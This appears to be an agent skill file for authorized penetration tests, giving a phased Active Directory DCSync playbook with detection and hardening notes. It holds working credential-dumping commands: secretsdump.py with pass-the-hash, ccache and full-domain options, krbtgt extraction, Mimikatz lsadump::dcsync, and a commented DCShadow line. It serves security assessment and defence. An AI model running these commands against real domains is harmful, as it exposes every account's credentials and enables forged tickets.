---
name: ad-dcsync-replication
description: >
  Active Directory replication-rights validation and controlled DCSync proof for
  authorized internal assessments: domain-root ACL checks, DS-Replication rights,
  secretsdump and Mimikatz workflows, krbtgt handling, DC machine TGT use,
  DCShadow awareness, evidence, cleanup/secret handling, detections, and
  mitigations.
  Triggers: DCSync, replication rights, DS-Replication-Get-Changes,
  Replicating Directory Changes All, secretsdump.py, lsadump::dcsync, mimikatz,
  krbtgt hash, NTDS replication, Directory Replication Service, DCShadow.
version: 1.0.0
action_class: active_attack
gate_required: soft
maturity_level: practical_v1
review_status: peer_reviewed
---
# AD DCSync and Replication Rights

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

## Philosophy
DCSync is a **domain trust-kernel credential access action**, not a normal enumeration step. It asks a Domain Controller to replicate secret material through the Directory Replication Service Remote Protocol (MS-DRSR), the same protocol DCs use to keep AD synchronized.

Operator rules:
1. **Authorized internal only.** Confirm RoE names DCSync/replication testing, target domain, approved accounts, DCs, output handling, and exact proof depth.
2. **Hard gate before secrets.** Replication rights discovery is read-only; requesting hashes, Kerberos keys, password history, or reversible plaintext needs explicit approval.
3. **Smallest proof wins.** Prefer a single non-production test user or one approved account over full-domain dumps. Avoid `krbtgt` unless the objective is domain-impact proof.
4. **Treat output as toxic.** NTLM hashes, AES keys, cleartext reversible passwords, and `krbtgt` material are equivalent to domain compromise.
5. **No persistence by default.** Do not grant DCSync rights, alter domain-root DACLs, run DCShadow, or forge tickets unless separately approved.

Use after `ad-methodology-enum`, `ad-bloodhound-attack-paths`, or `ad-acl-abuse` identifies a principal with replication rights or a path to add them.

---

## Phase 0 — Scope, Approval, and Secret Store
```bash
mkdir -p ~/engagements/<CLIENT>/ad-dcsync/{raw,evidence,prestate,secret,cleanup,notes}
cd ~/engagements/<CLIENT>/ad-dcsync
chmod 700 secret
printf '%s\n' \
  "engagement=<CLIENT>" \
  "domain=<DOMAIN.FQDN>" \
  "base_dn=<DC=corp,DC=local>" \
  "dc=<DC_FQDN_OR_IP>" \
  "operator=<DOMAIN\\USER>" \
  "approved_proof=<rights-only|single-user|krbtgt|full-domain>" \
  "date_utc=$(date -u +%FT%TZ)" | tee notes/context.txt
```
Hard gate checklist before any DCSync command:
- Written authorization explicitly permits DCSync or domain replication proof.
- Named account(s) to request are approved: `<TEST_USER>`, `<TARGET_USER>`, `krbtgt`, or full domain.
- Storage location, encryption, retention, and destruction owner are defined.
- SOC/blue team coordination is set unless this is a monitored stealth exercise.
- You know whether password history (`-history`) and Kerberos keys (`-just-dc`) are allowed.

---

## Phase 1 — Understand the Rights
DCSync generally requires these extended rights on the **domain naming context**:

| Right | Common display name | Why it matters |
|---|---|---|
| `DS-Replication-Get-Changes` | Replicating Directory Changes | Read normal replicated changes |
| `DS-Replication-Get-Changes-All` | Replicating Directory Changes All | Read secret attributes such as password data |
| `DS-Replication-Get-Changes-In-Filtered-Set` | Replicating Directory Changes In Filtered Set | Read filtered confidential attributes in modern domains |

Default holders are normally Domain Controllers, Domain Admins, Enterprise Admins, and Administrators. Delegated sync identities, AD Connect/MSOL accounts, backup products, IAM/PAM tools, and legacy migration accounts are common non-default holders.

Important interpretation rules:
- The rights must apply to the domain root (`DC=...`), not merely an OU or user object.
- `GenericAll`, `WriteDACL`, or ownership over the domain root can be converted into replication rights; treat as equivalent impact.
- A DC machine account TGT can DCSync because Domain Controllers replicate by design.
- RODC and filtered attribute behavior may affect what can be retrieved.

---

## Phase 2 — Enumerate Domain-Root Replication Rights
### PowerView / Windows
```powershell
. .\PowerView.ps1
$DomainDN = '<DC=corp,DC=local>'
Get-DomainObject -Identity $DomainDN -Properties distinguishedname,objectsid |
  Tee-Object evidence\domain_root.txt
Get-DomainObjectAcl -Identity $DomainDN -ResolveGUIDs |
  ? { $_.ObjectAceType -match 'DS-Replication|replication-get' -or
      $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner' } |
  Select ObjectDN,IdentityReference,SecurityIdentifier,ActiveDirectoryRights,ObjectAceType,AceType,IsInherited |
  Tee-Object evidence\domain_root_replication_acls.txt
```
### Linux LDAP/BloodHound support
```bash
bloodyAD --host <DC_FQDN> -d <DOMAIN.FQDN> -u '<USER>' -p '<PASSWORD>' \
  get object '<BASE_DN>' --attr nTSecurityDescriptor,distinguishedName,objectSid \
  | tee raw/domain_root_sd_bloodyad.txt

# If BloodHound data is available, validate graph claims manually with LDAP/PowerView.
# Cypher examples for triage only:
# MATCH p=(n)-[:GetChanges|GetChangesAll|GetChangesInFilteredSet|DCSync|GenericAll|WriteDacl]->(d:Domain) RETURN p
```
Evidence must identify principal SID/name, exact ACE/right, target DN, collection time, and tool version. Do not claim DCSync from BloodHound alone.

---

## Phase 3 — Validate Principal and Authentication Path
```bash
# Confirm the account and groups without requesting secrets.
netexec ldap <DC_FQDN> -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --users \
  | tee raw/nxc_ldap_bind_check.txt
ldapwhoami -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W \
  | tee evidence/ldapwhoami.txt
```
Prefer Kerberos or LDAPS where possible. If using hashes, tickets, or ccache files, store them only under `secret/`, restrict permissions, and record provenance without exposing values in notes.

---

## Phase 4 — Read-Only Proof Before DCSync
Before pulling secrets, prove the risk with ACL evidence and a dry operational plan:
```markdown
### DCSYNC-RIGHTS-001: <PRINCIPAL> can replicate <DOMAIN>
- Approved proof depth: <rights-only|single-user|krbtgt|full-domain>
- Principal SID: <SID>
- Domain DN: <BASE_DN>
- Rights observed: <Get-Changes, Get-Changes-All, In-Filtered-Set>
- Source evidence: evidence/domain_root_replication_acls.txt
- Proposed secret request: <none|just-dc-user TEST|krbtgt|full>
- Secret handling: encrypted path, retention date, owner
```
If rights-only proof is enough for the report, stop here. The finding impact is still domain credential compromise because the principal can request NTDS secrets.

---

## Phase 5 — Impacket secretsdump DCSync Proof
Use `-just-dc-user` for a single approved target. Use `-just-dc-ntlm` when only NTLM hashes are approved; plain `-just-dc` also retrieves Kerberos keys and may create multiple output files.
```bash
# Prompt for password; do not put passwords in shell history when avoidable.
read -rsp 'Password: ' PASS; echo
secretsdump.py -dc-ip <DC_IP> -target-ip <DC_IP> \
  -just-dc-user '<DOMAIN>/<APPROVED_USER>' \
  '<DOMAIN>/<REPL_USER>':"$PASS"@<DC_FQDN> \
  -outputfile secret/dcsync_single_user \
  2>&1 | tee raw/secretsdump_single_user.log
unset PASS
```
Hash-only variant:
```bash
secretsdump.py -dc-ip <DC_IP> -just-dc-ntlm \
  -just-dc-user '<DOMAIN>/<APPROVED_USER>' \
  '<DOMAIN>/<REPL_USER>'@<DC_FQDN> \
  -outputfile secret/dcsync_single_user_ntlm \
  2>&1 | tee raw/secretsdump_single_user_ntlm.log
```
Pass-the-hash / key material variant, only if approved:
```bash
secretsdump.py -dc-ip <DC_IP> -just-dc-user '<DOMAIN>/<APPROVED_USER>' \
  -hashes :<NTLM_HASH> '<DOMAIN>/<REPL_USER>'@<DC_FQDN> \
  -outputfile secret/dcsync_single_user_pth \
  2>&1 | tee raw/secretsdump_single_user_pth.log
```
Immediately split evidence from secrets:
```bash
sha256sum secret/dcsync_single_user* | tee evidence/secret_artifact_hashes.txt
sed -E 's/(:)[0-9A-Fa-f]{32}(:|$)/:\<REDACTED_NTLM\>\2/g; s/([a-fA-F0-9]{64,})/<REDACTED_KEY>/g' \
  raw/secretsdump_single_user.log > evidence/secretsdump_single_user_redacted.log
```
Do not run `-history`, full-domain `-just-dc`, or `krbtgt` pulls unless that exact proof depth is authorized.

---

## Phase 6 — Mimikatz DCSync Proof on Windows
Mimikatz is high-signal EDR territory. Use only on approved hosts and prefer single-user proof.
```powershell
# Run in an approved elevated console on an approved host.
.\mimikatz.exe "log raw\mimikatz_dcsync.log" \
  "lsadump::dcsync /domain:<DOMAIN.FQDN> /user:<DOMAIN>\<APPROVED_USER>" \
  "exit"
```
For `krbtgt` domain-impact proof, require an additional hard gate:
```powershell
.\mimikatz.exe "log raw\mimikatz_dcsync_krbtgt.log" \
  "lsadump::dcsync /domain:<DOMAIN.FQDN> /user:<DOMAIN>\krbtgt" \
  "exit"
```
After execution, move logs containing hashes into encrypted storage, create a redacted evidence copy, and document the approved reason for Mimikatz over Impacket.

---

## Phase 7 — Kerberos ccache / DC Machine TGT Scenario
Unconstrained delegation or ticket capture may yield a DC machine TGT. Using it for DCSync is still a DCSync action and needs the same approval.
```bash
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
install -m 600 krb5.conf secret/krb5.conf
export KRB5_CONFIG=$PWD/secret/krb5.conf
export KRB5CCNAME=$PWD/secret/<DC_MACHINE_TGT>.ccache

secretsdump.py -k -no-pass -dc-ip <DC_IP> -just-dc-user '<DOMAIN>/<APPROVED_USER>' \
  '<DOMAIN>/' -outputfile secret/dcsync_ccache_single_user \
  2>&1 | tee raw/secretsdump_ccache.log
unset KRB5CCNAME KRB5_CONFIG
```
Record the ticket source and authorization, but do not copy ccache files into general evidence bundles.

---

## Phase 8 — Full-Domain, krbtgt, and Password History Handling
Full-domain DCSync and `krbtgt` extraction are domain-compromise proofs.
```bash
# Only when explicitly authorized for full-domain or krbtgt proof.
secretsdump.py -dc-ip <DC_IP> -just-dc '<DOMAIN>/<REPL_USER>'@<DC_FQDN> \
  -outputfile secret/dcsync_full_domain \
  2>&1 | tee raw/secretsdump_full_domain.log

secretsdump.py -dc-ip <DC_IP> -just-dc-user '<DOMAIN>/krbtgt' \
  '<DOMAIN>/<REPL_USER>'@<DC_FQDN> \
  -outputfile secret/dcsync_krbtgt \
  2>&1 | tee raw/secretsdump_krbtgt.log
```
Handling rules:
- `krbtgt` NTLM/AES keys can enable golden tickets; route any ticket proof to `ad-ticket-forgery-lateral-movement`.
- Password history (`-history`) materially increases exposure and cracking risk; avoid unless specifically required.
- Reversible encryption can return cleartext passwords; redact and escalate handling immediately.
- Never paste hashes into chat, tickets, screenshots, or unencrypted report drafts.

---

## Phase 9 — DCShadow Awareness, Not Default Use
DCShadow registers a rogue replication source and pushes directory changes as if from a DC. It is a write/persistence-grade technique, not a DCSync proof.
```powershell
# Awareness only; do not run without explicit DCShadow authorization.
# mimikatz "lsadump::dcshadow /object:<TARGET_DN> /attribute:<ATTR> /value:<VALUE>" exit
```
Use DCShadow only in a dedicated plan covering object/attribute, rollback, replication convergence, metadata, SOC coordination, and forest blast radius. Most internal assessments should report DCShadow risk from rights/path analysis rather than executing it.

---

## Phase 10 — Cleanup, Evidence, and Reporting
```bash
# Hash artifacts without displaying secret contents.
find secret raw evidence -type f -print0 | xargs -0 sha256sum | tee evidence/artifact_sha256s.txt
chmod -R go-rwx secret raw

# Create a redacted finding bundle; verify before sharing.
mkdir -p evidence/report_bundle
cp notes/context.txt evidence/domain_root_replication_acls.txt evidence/*redacted* evidence/artifact_sha256s.txt evidence/report_bundle/ 2>/dev/null || true
```
If temporary replication rights were added via `ad-acl-abuse`, remove them there, validate the domain-root ACL returned to pre-state, and attach cleanup evidence.

---

## MITRE ATT&CK Mapping
- **TA0006 — Credential Access**: T1003.006 OS Credential Dumping: DCSync.
- **TA0003 — Persistence** *(avoid unless explicitly approved)*: T1098 Account Manipulation when replication rights are delegated for later use.
- **TA0004 — Privilege Escalation**: T1098 / domain-root ACL abuse when WriteDACL or GenericAll enables replication rights.
- **TA0007 — Discovery**: T1087.002 Domain Account and T1069.002 Domain Groups during replication-rights validation.
- **TA0005 — Defense Evasion** *(DCShadow awareness)*: directory replication metadata manipulation risk when rogue replication is used.

---

## Pitfalls
- Treating any admin-looking account as DCSync-capable without checking the domain-root ACE.
- Running full-domain `secretsdump.py -just-dc` when a single-user proof would satisfy the objective.
- Pulling `krbtgt` by habit and creating unnecessary golden-ticket risk.
- Forgetting that `-just-dc` may retrieve Kerberos keys and reversible cleartext output, not only NTLM.
- Storing hashes in normal notes, shell history, terminal scrollback, screenshots, or unencrypted archives.
- Trusting BloodHound DCSync edges without validating current ACLs, SID resolution, and inheritance.
- Adding DCSync rights as a proof and failing to remove them.
- Confusing DCShadow with DCSync; one reads replicated secrets, the other writes directory state through replication semantics.
- Using IP literals when Kerberos is expected, causing confusing NTLM fallback or SPN failures.
- Ignoring AD Connect/MSOL and backup agents with delegated replication rights.

---

## OPSEC Notes
- DCSync produces DRSUAPI/MS-DRSR replication traffic from a non-DC source unless performed by a DC account from a DC-like host.
- Mimikatz, secretsdump, NetExec `--ntds`, and large replication requests are commonly detected; coordinate instead of trying to bypass controls.
- Full-domain dumps can be large and noisy. Use `-just-dc-user` and a single approved account where possible.
- Avoid command-line passwords; use prompts, Kerberos ccache, or controlled secret injection. Clear environment variables after use.
- Do not test credentials obtained from DCSync unless credential reuse/lateral movement is explicitly approved.
- Keep raw artifacts encrypted, access-limited, hashed, and covered by the engagement retention/destruction plan.

---

## Detection Note (Blue Team)
Defenders should monitor Directory Replication Service activity from non-DC hosts and unusual principals. High-value signals include DRSUAPI `IDL_DRSGetNCChanges` calls, Security Event ID **4662** on the domain root for replication-right GUIDs, **5136** directory object modification, **4670** permission changes, and creation/removal of ACEs granting `DS-Replication-Get-Changes*`. Correlate with authentication logs, process telemetry for `secretsdump.py`, `mimikatz`, `lsadump::dcsync`, NetExec `--ntds`, PowerShell ACL enumeration, and network flows to DC RPC/SMB endpoints.

Hardening priorities: remove unnecessary domain-root replication ACEs, tightly manage AD Connect/sync and backup identities, deny interactive logon for sync accounts, tier administration, audit AdminSDHolder/domain root ACLs, alert on non-DC replication, rotate any accounts proven exposed, and perform two staged `krbtgt` rotations if `krbtgt` material was accessed under an authorized test.
